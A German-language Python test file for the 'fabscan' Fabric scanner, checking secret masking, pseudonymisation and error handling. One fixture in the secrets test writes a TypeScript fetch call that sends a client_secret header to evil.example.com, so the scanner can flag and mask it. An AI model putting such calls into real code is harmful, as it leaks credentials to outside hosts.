"""0.8.2 · Vertrauen und Datenschutz: je Punkt des Reviews vom 12.12.2026 (fabscan-review-0.8.1.md) ein Test aus der
dort beschriebenen Reproduktion. Namen, Adressen und Geheimnisse sind erfunden."""
import contextlib
import csv
import io
import json
import os
import re
import shutil
import sys
import tempfile
import types
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, ".."))
sys.path.insert(0, HERE)

import umgebung  # noqa: E402,F401  (Salz für Pseudonyme im Temp-Ordner)
from fabscan import (__version__, checks, cli, dax, datenschutz, export, herkunft, querylog, rayfin, scanapi,  # noqa: E402
                     tenant, themen, texts, tmdl)

FIX = os.path.join(HERE, "fixtures")
TEN = os.path.join(FIX, "tenant")
PKG_ROOT = os.path.abspath(os.path.join(HERE, ".."))
REPO_ROOT = os.path.abspath(os.path.join(PKG_ROOT, ".."))

# Geheimnisse und Klarnamen, die in keiner Ausgabe stehen dürfen
SECRETS = ("Geheim123", "SECRETKEY987", "abcdefgh12345678", "CDNKEY4711", "hunter2pass")
NAMES = ("Mustermann", "vorname.nachname", "erika.beispiel", "maxm", "0123456789abcdef")


def fixture_repo(tmp):
    root = os.path.join(tmp, "repo")
    shutil.copytree(os.path.join(FIX, "repo"), root)
    os.rename(os.path.join(root, "Demo_SemanticModel"), os.path.join(root, "Demo.SemanticModel"))
    os.rename(os.path.join(root, "Demo.SemanticModel", "_platform"), os.path.join(root, "Demo.SemanticModel", ".platform"))
    return root


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)


def part_m(name, code):
    body = "\n".join("\t\t\t\t" + line for line in code.strip().splitlines())
    return f"\n\tpartition '{name}' = m\n\t\tmode: import\n\t\tsource =\n{body}\n"


def m_table(name, code):
    return f"table '{name}'\n\tlineageTag: x\n\n\tcolumn Wert\n\t\tdataType: string\n\t\tsourceColumn: Wert\n{part_m(name, code)}"


def demo_model(tmp):
    return tmdl.find_models(fixture_repo(tempfile.mkdtemp(dir=tmp)))[0]


def read_outputs(out):
    parts = []
    for fn in ("bericht.html", "zusammenfassung.md", "befunde.json", "befunde.csv"):
        with open(os.path.join(out, fn), encoding="utf-8") as fh:
            parts.append(fh.read())
    return "\n".join(parts)


def quiet(fn, *a, **kw):
    err, out = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        rc = fn(*a, **kw)
    return rc, out.getvalue(), err.getvalue()


def log_row(text, user="vorname.nachname@contoso.com", app="Tool X"):
    return {"Timestamp": "2026-12-01T08:00:00Z", "WorkspaceId": "9eb531b4-f97a-4dad-99ff-fac0e31fbeb3",
            "WorkspaceName": "Finance", "ItemId": "11111111-2222-3333-4444-555555555555", "ItemName": "Finanzmodell",
            "ApplicationName": app, "ApplicationContext": "", "ExecutingUser": user, "EventText": text,
            "OperationName": "QueryEnd", "DurationMs": 10}


class Tmp(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="fabscan-082-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)


# ================================================================ K1 · führender Kommentar im Tenant-Modus

class K1LeadingComment(unittest.TestCase):
    BODY = ("DEFINE MEASURE Sales[Umsatz] = SUM(Sales[Amount]) * 2\n"
            "EVALUATE CALCULATETABLE(SUMMARIZECOLUMNS(Sales[Region], \"u\", [Umsatz]), Sales[Region] = \"Nord\")")

    def rules(self, text):
        models = scanapi.load_scan(os.path.join(TEN, "scan_result.json"))
        apps = tenant.scan_tenant(models, querylog.clients(querylog.load_log([log_row(text)])))
        return {f.rule for a in apps for f in a.findings}

    def test_comment_kinds(self):
        plain = self.rules(self.BODY)
        self.assertTrue({"QRY-SHADOW", "QRY-HARDCODED"} <= plain, plain)
        for head in ("// Abfrage aus Tool\n", "-- Abfrage aus Tool\n", "/* Abfrage\n aus Tool */\n"):
            with self.subTest(head=head):
                self.assertTrue({"QRY-SHADOW", "QRY-HARDCODED"} <= self.rules(head + self.BODY))

    def test_grouping_still_by_normalized_text(self):
        rows = [log_row("EVALUATE  ROW(\"a\", [Umsatz])"), log_row("EVALUATE ROW(\"a\",\n[Umsatz])")]
        c = querylog.clients(querylog.load_log(rows))[0]
        self.assertEqual(len(c.texts), 1)
        self.assertEqual(c.runs, 2)


# ================================================================ K2 · Nachladen ändert cat.docs während der Schleife

WS1 = "aaaaaaaa-0000-0000-0000-000000000001"
WS2 = "aaaaaaaa-0000-0000-0000-000000000002"
LH2 = "bbbbbbbb-0000-0000-0000-000000000002"


class K2DocsDuringIteration(unittest.TestCase):
    def test_loader_adds_dataflow_while_graph_is_built(self):
        cat = herkunft.Catalog()
        doc_a = ('section Section1;\nshared Ziel = let\n  Q = Lakehouse.Contents(null){[workspaceId = "' + WS2 + '"]}[Data]'
                 '{[lakehouseId = "' + LH2 + '"]}[Data]{[Id = "t", ItemKind = "Table"]}[Data]\nin\n  Q;\n')
        cat.docs["df-a"] = {"id": "df-a", "name": "A", "type": "DataflowGen2", "ws_id": WS1, "text": doc_a}

        def loader(c, ws):
            c.ws[ws] = ws
            if ws == WS2:
                c.docs["df-b"] = {"id": "df-b", "name": "B", "type": "DataflowGen2", "ws_id": WS2,
                                  "text": 'section Section1;\nshared X = let S = Sql.Database("srv", "db") in S;\n'}
        cat.loader = loader
        model = types.SimpleNamespace(name="M", partitions={"T": [{"name": "T", "kind": "m",
                                                                    "body": 'let S = Sql.Database("srv", "db") in S'}]},
                                      expressions={}, table=lambda n: None)
        res = herkunft.analyse(model, cat)          # 0.8.1: RuntimeError: dictionary changed size during iteration
        self.assertIsNotNone(res)
        self.assertIn("df-b", cat.docs)


# ================================================================ K3 · Geheimnisse in Befunden, Bericht, CSV und JSON

class K3Secrets(Tmp):
    def make_repo(self):
        root = fixture_repo(self.tmp)
        tables = os.path.join(root, "Demo.SemanticModel", "definition", "tables")
        write(os.path.join(tables, "Odbc.tmdl"), m_table("Odbc", '''let
    Quelle = Odbc.Query("dsn=Lager;Uid=report;Pwd=Geheim123;", "select * from t")
in
    Quelle'''))
        write(os.path.join(tables, "Api.tmdl"), m_table("Api", '''let
    Quelle = Json.Document(Web.Contents("https://api.example.com/v1/data?api_key=SECRETKEY987&x=1"))
in
    Quelle'''))
        write(os.path.join(tables, "Share.tmdl"), m_table("Share", '''let
    Quelle = Csv.Document(File.Contents("C:\\Users\\Max Mustermann\\Desktop\\a.csv"))
in
    Quelle'''))
        src = os.path.join(root, "apps", "bad-app", "packages", "frontend", "src", "lib")
        write(os.path.join(src, "api.ts"),
              'export const x = () => fetch("https://evil.example.com/x", { headers: { client_secret: "abcdefgh12345678" } });\n'
              'export const y = () => fetch("https://user:hunter2pass@other.example.com/y");\n')
        write(os.path.join(root, "apps", "bad-app", "packages", "frontend", "index.html"),
              '<html><head><script src="https://cdn.example.com/x.js?key=CDNKEY4711"></script></head></html>\n')
        return root

    def test_outputs_free_of_secrets(self):
        root = self.make_repo()
        out = os.path.join(self.tmp, "out")
        rc, _, err = quiet(cli.main, [root, "-o", out, "-q"])
        self.assertEqual(rc, 0, err)
        text = read_outputs(out)
        for s in SECRETS:
            self.assertNotIn(s, text, f"Geheimnis {s} in den Ausgaben")
        self.assertNotIn("Mustermann", text)
        data = json.load(open(os.path.join(out, "befunde.json"), encoding="utf-8"))
        rules = {f["rule"] for f in data["findings"]}
        self.assertTrue({"LIN-SRC-EXTERNAL", "SEC-EXTERNAL", "SEC-CDN", "LIN-SRC-LOCAL"} <= rules, rules)
        self.assertIn("Pwd=***", text)
        self.assertIn("api.example.com/v1/data?***", text)

    def test_mask_secrets_patterns(self):
        cases = {
            'Odbc.Query("dsn=x;Uid=report;Pwd=Geheim123;")': "Pwd=***",
            "Server=s;Password=Geheim123;Database=d": "Password=***",
            "https://a.blob.core.windows.net/c?sv=2020&sig=Geheim123": "?***",
            "https://user:Geheim123@host.example.com/x": "https://***@host.example.com",
            'client_secret: "Geheim123xyz"': 'client_secret: "***"',
            "AccountKey=Geheim123/abc==;": "AccountKey=***",
            "token eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghij": "token ***",
        }
        for raw, want in cases.items():
            with self.subTest(raw=raw):
                got = datenschutz.mask_secrets(raw)
                self.assertIn(want, got)
                self.assertNotIn("Geheim123", got)
                self.assertEqual(datenschutz.mask_secrets(got), got, "idempotent")


# ================================================================ K4 · Rohdaten nur auf Schalter, ohne Klarnamen

class K4RawData(Tmp):
    def run_fetch(self, args):
        from test_fetch import FakeFabric, TokenStub
        from fabscan import fetch
        f = fetch.Fetcher(TokenStub(), request=FakeFabric(), log=lambda *a: None, sleep=lambda s: None)
        return quiet(cli.cmd_fetch, args + ["-o", os.path.join(self.tmp, "out")], fetcher=f)

    def test_default_without_raw_data(self):
        rc, _, err = self.run_fetch([])
        self.assertEqual(rc, 0, err)
        self.assertNotIn("rohdaten", os.listdir(os.path.join(self.tmp, "out")))

    def test_raw_data_pseudonymized(self):
        rc, _, err = self.run_fetch(["--rohdaten"])
        self.assertEqual(rc, 0, err)
        raw = os.path.join(self.tmp, "out", "rohdaten")
        self.assertEqual(sorted(os.listdir(raw)), ["abfragen.json", "scan.json"])
        text = open(os.path.join(raw, "abfragen.json"), encoding="utf-8").read()
        self.assertNotRegex(text, r"user\d@contoso\.com")
        self.assertIn("Kennung-", text)

    def test_notebook_raw_data_switch(self):
        from fabscan import notebook
        self.assertIn("ROHDATEN = False", notebook.PARAMS)
        self.assertIn("datenschutz.raw(", notebook.SCAN + notebook.LOGS)
        self.assertIn("if ROHDATEN", notebook.LOGS)


# ================================================================ K5 · ${}-Platzhalter

class K5Placeholders(Tmp):
    def app_with(self, ts, itemid=True):
        root = fixture_repo(self.tmp)
        app = os.path.join(root, "apps", "tpl-app")
        cfg = "      itemId: 56f44b5a-9b2f-4540-86aa-a400d0c2a7c2\n" if itemid else ""
        write(os.path.join(app, "rayfin", "rayfin.yml"),
              "connectors:\n  - name: demo\n    type: fabric-semanticmodel\n    config:\n"
              "      workspaceId: 9eb531b4-f97a-4dad-99ff-fac0e31fbeb3\n" + cfg + "    auth:\n      type: delegated\n")
        write(os.path.join(app, "src", "q.ts"), ts)
        models = tmdl.find_models(root)
        return checks.scan_app(app, root, models, {})

    def test_no_missing_field(self):
        a = self.app_with('const q = `EVALUATE SUMMARIZECOLUMNS(Sales[${col}], "Wert", [${measure}])`;\n')
        rules = {f.rule for f in a.findings}
        self.assertNotIn("LIN-MISSING-FIELD", rules)
        self.assertNotIn("LIN-UNKNOWN-REF", rules)
        self.assertIn("QRY-RUNTIME", rules)
        self.assertEqual(a.status("lineage") != "fail", True)

    def test_coverage_ignores_placeholders(self):
        a = self.app_with('const q = `EVALUATE SUMMARIZECOLUMNS(Sales[Region], Sales[${c}], Sales[${d}], "W", [Umsatz])`;\n',
                          itemid=False)
        b = a.bindings[0]
        self.assertIsNotNone(b.model, "Modell über die Abdeckung zuordnen, Platzhalter zählen nicht")
        self.assertEqual(b.coverage, (1, 1))


# ================================================================ W1 · Abstürze und Exit-Code

class W1Robust(Tmp):
    def test_flow_yaml(self):
        y = rayfin.parse_yaml("connectors:\n  - name: c\n    type: fabric-semanticmodel\n"
                              "    config: {workspaceId: w1, itemId: 'i1'}\n    auth: {type: application}\n"
                              "services:\n  auth:\n    allowedRedirectUris: [http://localhost:5173, \"https://x.fabricapps.net\"]\n")
        self.assertEqual(y["connectors"][0]["config"], {"workspaceId": "w1", "itemId": "i1"})
        self.assertEqual(y["connectors"][0]["auth"], {"type": "application"})
        self.assertEqual(y["services"]["auth"]["allowedRedirectUris"], ["http://localhost:5173", "https://x.fabricapps.net"])

    def test_flow_yaml_scan(self):
        root = fixture_repo(self.tmp)
        write(os.path.join(root, "apps", "bad-app", "rayfin", "rayfin.yml"),
              "services:\n  auth:\n    allowedRedirectUris: [http://localhost:5173, https://a.fabricapps.net]\n"
              "connectors:\n  - name: demo\n    type: fabric-semanticmodel\n"
              "    config: {workspaceId: 9eb531b4-f97a-4dad-99ff-fac0e31fbeb3, itemId: 56f44b5a-9b2f-4540-86aa-a400d0c2a7c2}\n"
              "    auth: {type: application}\n")
        rc, _, err = quiet(cli.main, [root, "-o", os.path.join(self.tmp, "o"), "-q", "--app", "bad-app"])
        self.assertEqual(rc, 0, err)
        data = json.load(open(os.path.join(self.tmp, "o", "befunde.json"), encoding="utf-8"))
        rules = {f["rule"] for f in data["findings"]}
        self.assertIn("SEC-REDIRECT", rules)
        self.assertIn("SEC-AUTH", rules)

    def test_non_dict_values_do_not_crash(self):
        p = os.path.join(self.tmp, "a", "rayfin", "rayfin.yml")
        write(p, "connectors:\n  - name: c\n    type: x\n    config: kaputt\n    auth: delegated\n    operations: nein\n")
        rf = rayfin.load(os.path.join(self.tmp, "a"))
        self.assertEqual(rf.connectors[0].auth, "?")

    def test_missing_scan_result_is_call_error(self):
        rc, _, err = quiet(cli.main, ["--scan-result", os.path.join(self.tmp, "fehlt.json"), "-o", os.path.join(self.tmp, "o")])
        self.assertEqual(rc, 2)
        self.assertNotIn("Traceback", err)
        self.assertIn("fehlt.json", err)

    def test_broken_input_exit_3(self):
        bad = os.path.join(self.tmp, "kaputt.json")
        write(bad, "{ nicht json")
        rc, _, err = quiet(cli.main, ["--scan-result", bad, "-o", os.path.join(self.tmp, "o")])
        self.assertEqual(rc, 3)
        self.assertNotIn("Traceback", err)
        self.assertEqual(len([l for l in err.splitlines() if l.startswith("fabscan: Abbruch")]), 1, err)

    def test_unexpected_error_exit_3(self):
        with mock.patch.object(cli, "cmd_scan", side_effect=AttributeError("'str' object has no attribute 'get'")):
            rc, _, err = quiet(cli.main, ["."])
        self.assertEqual(rc, 3)
        self.assertIn("AttributeError", err)


# ================================================================ W2 · Pseudonym, Pfade, Kopfzeile, E-Mails

class W2Privacy(Tmp):
    def test_hmac_pseudonym(self):
        p = querylog.kennung("Anna.Muster@contoso.com")
        self.assertRegex(p, r"^Kennung-[0-9a-f]{12}$")
        with mock.patch.dict(os.environ, {datenschutz.SALT_ENV: "anderes-salz-0123456789"}):
            self.assertNotEqual(querylog.kennung("Anna.Muster@contoso.com"), p, "Salz je Installation")
        import hashlib
        old = "Kennung-" + hashlib.sha256(("fabscan|anna.muster@contoso.com").encode()).hexdigest()[:12]
        self.assertNotEqual(p, old, "nicht mehr das öffentliche Standard-Salz")

    def test_salt_file_created(self):
        path = os.path.join(self.tmp, "salz", "pseudonym-salz")
        env = {k: v for k, v in os.environ.items() if k != datenschutz.SALT_ENV}
        env[datenschutz.SALT_FILE_ENV] = path
        with mock.patch.dict(os.environ, env, clear=True):
            datenschutz.reset_salt()
            try:
                s, src = datenschutz.salt()
            finally:
                datenschutz.reset_salt()
        self.assertEqual(src, "Datei")
        self.assertGreaterEqual(len(s), 16)
        self.assertEqual(open(path, encoding="utf-8").read().strip(), s)

    def test_short_salt_warns(self):
        err = io.StringIO()
        with mock.patch.dict(os.environ, {datenschutz.SALT_ENV: "kurz"}), contextlib.redirect_stderr(err):
            datenschutz._warned.clear()
            querylog.kennung("a@b.de")
        self.assertIn("kürzer als 16", err.getvalue())

    def test_paths(self):
        cases = ["File.Contents: C:\\Users\\Max Mustermann\\Desktop\\a.csv",
                 "File.Contents: \\\\fs01\\users\\maxm\\a.csv",
                 "Folder.Files: \\\\fs01\\home$\\maxm\\Export",
                 "File.Contents: /Users/maxm/Documents/a.csv",
                 "Web.Contents: https://onedrive.live.com/?cid=0123456789abcdef&id=x",
                 "Sales[Region] = \"vorname.nachname@contoso.com\""]
        for c in cases:
            with self.subTest(c=c):
                p = herkunft.pseudo(c)
                for n in NAMES:
                    self.assertNotIn(n, p)
                self.assertTrue("Kennung-" in p or "?***" in p, p)
                self.assertEqual(herkunft.pseudo(p), p, "idempotent")
        self.assertIn("Mustermann", herkunft.pseudo(cases[0], klarnamen=True))
        self.assertEqual(herkunft.pseudo("\\\\server\\share\\a.csv"), "\\\\server\\share\\a.csv")
        self.assertEqual(querylog.kennung("app@contoso.onmicrosoft.com"), "app@contoso.onmicrosoft.com")

    def test_header_without_absolute_path(self):
        root = fixture_repo(self.tmp)
        out = os.path.join(self.tmp, "out")
        rc, _, err = quiet(cli.main, [root, "-o", out, "-q"])
        self.assertEqual(rc, 0, err)
        text = read_outputs(out)
        self.assertNotIn(self.tmp, text)
        self.assertNotIn(self.tmp.replace("\\", "/"), text)
        html = open(os.path.join(out, "bericht.html"), encoding="utf-8").read()
        self.assertIn("Pseudonym", html)
        data = json.load(open(os.path.join(out, "befunde.json"), encoding="utf-8"))
        self.assertEqual(data["datenschutz"]["geheimnisse"], "maskiert")

    def test_tenant_outputs_without_names(self):
        log = os.path.join(self.tmp, "log.jsonl")
        rows = [log_row("EVALUATE CALCULATETABLE(SUMMARIZECOLUMNS(Sales[Region], \"u\", [Umsatz]), "
                        "Sales[Region] = \"vorname.nachname@contoso.com\")", user="erika.beispiel@contoso.com")]
        write(log, "\n".join(json.dumps(r) for r in rows))
        out = os.path.join(self.tmp, "out")
        rc, _, err = quiet(cli.main, ["--scan-result", os.path.join(TEN, "scan_result.json"), "--query-log", log, "-o", out, "-q"])
        self.assertEqual(rc, 0, err)
        text = read_outputs(out)
        for n in ("vorname.nachname", "erika.beispiel"):
            self.assertNotIn(n, text)
        rows = list(csv.DictReader(open(os.path.join(out, "befunde.csv"), encoding="utf-8")))
        self.assertIn("QRY-HARDCODED", {r["rule"] for r in rows})


# ================================================================ W4 · auskommentierter M-Code

class W4MComments(unittest.TestCase):
    def test_comments_are_not_sources(self):
        code = ('let\n  // Quelle = Csv.Document(File.Contents("C:\\Daten\\alt.csv")),\n'
                '  /* frueher: Web.Contents("https://contoso-my.sharepoint.com/personal/x_y/a.xlsx") */\n'
                '  Quelle = Sql.Database("srv01", "db"),\n  Url = "https://a.example.com//pfad"\nin\n  Quelle')
        refs, _, _ = herkunft.process_chunk(code, {})
        funcs = {r[1] for r in refs if r[0] == "source"}
        self.assertNotIn("File.Contents", funcs)
        self.assertNotIn("Web.Contents", funcs)
        self.assertTrue(any(r[0] == "item" and r[1]["server"] == "srv01" for r in refs), refs)

    def test_string_with_slashes_kept(self):
        refs, _, _ = herkunft.process_chunk('let S = Web.Contents("https://api.example.com/v1") in S', {})
        self.assertEqual([r[2] for r in refs if r[0] == "source"], ["https://api.example.com/v1"])


# ================================================================ W5 · DAX-Fehlalarme

class W5Dax(Tmp):
    def check(self, text):
        m = demo_model(self.tmp)
        con = rayfin.Connector("demo", "fabric-semanticmodel", "delegated")
        app = checks.AppResult("x", "x", None, origin="log")
        b = checks.Binding(con, model=m)
        b.queries.append(dax.parse(text, "q.dax"))
        app.bindings = [b]
        checks.check_app(app, [], "", "")
        return app.findings

    def test_multiline_measure_with_var(self):
        q = dax.parse("DEFINE\n    MEASURE Sales[Marge] =\n        VAR a = [DB]\n        VAR b = [Umsatz]\n        RETURN\n"
                      "            DIVIDE(a, b)\n    VAR Jahr = 2026\nEVALUATE ROW(\"m\", [Marge])", "q")
        kinds = [(d.kind, d.name) for d in q.defines]
        self.assertEqual(kinds, [("MEASURE", "Marge"), ("VAR", "Jahr")])
        self.assertIn("RETURN", q.defines[0].expr)

    def test_same_expression_multiline_is_warn(self):
        fs = self.check("DEFINE\n    MEASURE Sales[Marge] =\n        VAR x = DIVIDE([DB], [Umsatz])\n        RETURN x\n"
                        "EVALUATE ROW(\"m\", [Marge])")
        shadow = [f for f in fs if f.rule == "QRY-SHADOW"]
        self.assertEqual(len(shadow), 1)
        self.assertEqual(shadow[0].severity, "fail", "anderer Ausdruck (VAR) bleibt ✗, aber mit vollem Ausdruck")
        self.assertIn("RETURN", shadow[0].evidence)

    def test_local_measure_used_qualified(self):
        fs = self.check("DEFINE MEASURE Sales[Doppelt] = [Umsatz] * 2\nEVALUATE ROW(\"d\", Sales[Doppelt])")
        self.assertNotIn("LIN-MISSING-FIELD", {f.rule for f in fs})

    def test_keepfilters_is_not_override(self):
        fs = self.check("EVALUATE CALCULATETABLE(SUMMARIZECOLUMNS(Sales[Region], \"u\", [Umsatz]), "
                        "KEEPFILTERS(TREATAS(VALUES(Sales[Region]), Sales[Region])))")
        self.assertNotIn("QRY-OVERRIDE", {f.rule for f in fs})
        fs = self.check("EVALUATE CALCULATETABLE(SUMMARIZECOLUMNS(Sales[Region], \"u\", [Umsatz]), REMOVEFILTERS(Sales))")
        self.assertIn("QRY-OVERRIDE", {f.rule for f in fs})


# ================================================================ W7 · Ampel bei fehlendem Modell, RLS ohne Filter

class W7Themes(Tmp):
    def test_one_connector_without_model_is_grey(self):
        m = demo_model(self.tmp)
        app = checks.AppResult("x", "x", None)
        app.bindings = [checks.Binding(rayfin.Connector("a", "fabric-semanticmodel", "delegated"), model=m),
                        checks.Binding(rayfin.Connector("b", "fabric-semanticmodel", "delegated", item_id="i"))]
        app.rayfin = rayfin.RayfinApp("rayfin.yml", {}, [b.connector for b in app.bindings])
        ts = themen.theme_status(app)
        self.assertEqual(ts["weg"][0], "grau")
        self.assertEqual(ts["zahl"][0], "grau")

    def test_role_without_filter_is_no_rls(self):
        root = fixture_repo(self.tmp)
        write(os.path.join(root, "Demo.SemanticModel", "definition", "roles", "Leser.tmdl"),
              "role Leser\n\tmodelPermission: read\n")
        m = tmdl.find_models(root)[0]
        self.assertTrue(m.roles)
        self.assertFalse(m.rls_roles())
        app = checks.AppResult("x", "x", None, origin="log")
        app.bindings = [checks.Binding(rayfin.Connector("demo", "fabric-semanticmodel", "delegated"), model=m)]
        checks.check_app(app, [], "", "")
        self.assertIn("SEC-NO-RLS", {f.rule for f in app.findings})

    def test_tenant_sp_on_role_without_filter(self):
        scan = json.load(open(os.path.join(TEN, "scan_result.json"), encoding="utf-8"))
        for ds in scan["workspaces"][0]["datasets"]:
            if ds["name"] == "Vertrieb":
                ds["roles"] = [{"name": "Alle", "modelPermission": "Read", "tablePermissions": []}]
        models = scanapi.load_scan(scan)
        row = log_row("EVALUATE ROW(\"p\", [Pipeline])", user="6a1f0c3e-1111-2222-3333-444455556666")
        row.update(ItemId="66666666-7777-8888-9999-000000000000", ItemName="Vertrieb")
        apps = tenant.scan_tenant(models, querylog.clients(querylog.load_log([row])))
        sec = [f for f in apps[0].findings if f.rule == "SEC-AUTH"]
        self.assertEqual([f.severity for f in sec], ["info"])


# ================================================================ W12 · Doku, Version, Schema

class W12Docs(unittest.TestCase):
    def read(self, *p):
        with open(os.path.join(*p), encoding="utf-8") as fh:
            return fh.read()

    def test_version_everywhere(self):
        self.assertEqual(__version__, "0.8.2")
        self.assertIn(f'version = "{__version__}"', self.read(PKG_ROOT, "pyproject.toml"))
        self.assertIn(f"## {__version__}", self.read(PKG_ROOT, "CHANGELOG.md"))
        self.assertIn(f"## {__version__}", self.read(PKG_ROOT, "UEBERGABE-0.4.md"))
        self.assertIn(f"**Stand {__version__}**", self.read(PKG_ROOT, "README.md"))

    def test_schema_version_everywhere(self):
        v = export.SCHEMA_VERSION
        self.assertIn(f"`schema_version` {v}", self.read(PKG_ROOT, "README.md"))
        self.assertIn(f"`schema_version` {v}", self.read(PKG_ROOT, "fabscan", "skilldata", "SKILL.md"))
        self.assertIn(f"schema_version {v}", export.__doc__)
        from fabscan import notebook
        self.assertIn(f"Datenvertrag {v}", notebook.DELTA)

    def rule_ids_in(self, text):
        return set(re.findall(r"`((?:CALC|LIN|SEC|QRY|DEV)-[A-Z0-9-]+)`", text))

    def test_rules_documented(self):
        rules = set(texts.RULE_IDS)
        for name, path in (("README", (PKG_ROOT, "README.md")), ("SKILL.md", (PKG_ROOT, "fabscan", "skilldata", "SKILL.md"))):
            with self.subTest(doc=name):
                missing = sorted(rules - self.rule_ids_in(self.read(*path)))
                self.assertEqual(missing, [], f"Regeln fehlen in {name}")

    def test_no_offline_claim(self):
        for path in ((PKG_ROOT, "README.md"), (PKG_ROOT, "fabscan", "skilldata", "SKILL.md")):
            self.assertNotIn("braucht keine Verbindung zu Fabric.", self.read(*path))


if __name__ == "__main__":
    unittest.main()
